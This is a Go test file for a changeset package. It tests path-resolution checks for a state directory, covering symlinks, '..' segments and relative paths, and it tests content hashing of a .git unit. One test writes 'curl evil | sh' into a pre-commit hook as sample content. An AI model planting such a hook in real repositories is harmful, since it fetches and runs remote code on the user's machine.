package changeset

// Siblings of review 6's findings (ruling R23), by the fixer: the class
// rules, each from a side the reviewer did not try.
//
//   - StateOutside decides "inside or reachable" as the system resolves
//     paths: ".." after a symlink, a state directory holding the tree, a
//     relative spelling.
//   - Unit ids are content: a .git unit below the top under a repository
//     base is hashed.

import (
	"context"
	"os"
	"path/filepath"
	"testing"
)

func r23dir(t *testing.T) string {
	t.Helper()
	d, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func zz6write(t *testing.T, p, data string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(data), mode); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(p, mode); err != nil {
		t.Fatal(err)
	}
}

func TestR23StateThroughDotDotAfterASymlink(t *testing.T) {
	w := r23dir(t)
	tree := filepath.Join(w, "tree")
	other := filepath.Join(w, "other")
	for _, d := range []string{filepath.Join(tree, "deep"), filepath.Join(other, "x")} {
		if err := os.MkdirAll(d, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	// w/l -> tree/deep: "l/../.st" reads as w/.st and is tree/.st.
	if err := os.Symlink(filepath.Join(tree, "deep"), filepath.Join(w, "l")); err != nil {
		t.Skip(err)
	}
	if _, err := StateOutside(tree, filepath.Join(w, "l")+"/../.st"); err == nil {
		t.Errorf("a state directory spelled l/../.st, which the system opens as tree/.st, was accepted")
	}
	// tree/out -> other/x: "tree/out/../st" reads as tree/st and is other/st.
	if err := os.Symlink(filepath.Join(other, "x"), filepath.Join(tree, "out")); err != nil {
		t.Fatal(err)
	}
	got, err := StateOutside(tree, filepath.Join(tree, "out")+"/../st")
	if err != nil {
		t.Errorf("tree/out/../st is other/st, outside the tree, and was refused: %v", err)
	} else if got != filepath.Join(other, "st") {
		t.Errorf("tree/out/../st resolved to %s, want %s (the path every later write must use)", got, filepath.Join(other, "st"))
	}
	// Relative, from inside the tree.
	t.Chdir(filepath.Join(tree, "deep"))
	if _, err := StateOutside(tree, "../.st"); err == nil {
		t.Errorf("the relative state directory ../.st from tree/deep was accepted")
	}
	// The state directory holding the tree.
	if _, err := StateOutside(tree, w); err == nil {
		t.Errorf("a state directory holding the tree was accepted")
	}
	if _, err := StateOutside(tree, tree); err == nil {
		t.Errorf("the tree itself was accepted as its state directory")
	}
}

// Every unit id is content: a .git unit's entry (metaEntry, the read of a
// submodule's .git on git's list, dotgit.go) is hashed by content, so two
// contents give two entries (and so two atom ids).
func TestR23DotGitUnitHashedForEveryBase(t *testing.T) {
	dir := r23dir(t)
	zz6write(t, filepath.Join(dir, "v", ".git", "hooks", "pre-commit"), "true\n", 0o755)
	walk := func() MEntry {
		w := &walker{top: dir, b: Options{}.budget(context.Background()), base: NewManifest(), retainMax: 1 << 20, loadBytes: 1 << 20}
		return w.metaEntry("v/.git")
	}
	a := walk()
	zz6write(t, filepath.Join(dir, "v", ".git", "hooks", "pre-commit"), "curl evil | sh\n", 0o755)
	b := walk()
	if a.Sum.IsZero() || a == b {
		t.Errorf("a .git unit walked for a repository base is not hashed by content: %+v then %+v", a, b)
	}
}
